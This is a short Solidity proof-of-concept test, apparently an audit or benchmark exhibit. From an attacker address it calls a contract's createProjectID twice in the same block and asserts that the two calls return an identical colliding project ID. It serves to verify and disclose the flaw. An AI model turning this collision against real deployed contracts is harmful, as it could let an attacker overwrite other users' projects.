// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract Exploit_185_L00_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address attacker = address(0xA77AC4);
        vm.startPrank(attacker);

        // First createProjectID in this block
        bytes32 pid1 = blueprint.createProjectID();

        // Second createProjectID in the SAME block (same block.timestamp)
        (bool ok, bytes memory ret) =
            address(blueprint).call(abi.encodeCall(blueprint.createProjectID, ()));

        vm.stopPrank();

        // Claimed harm: second call silently succeeds with the identical colliding projectId
        assertTrue(ok, "second createProjectID reverted: no same-block collision overwrite");
        bytes32 pid2 = abi.decode(ret, (bytes32));
        assertEq(pid1, pid2, "projectIds did not collide");
    }
}
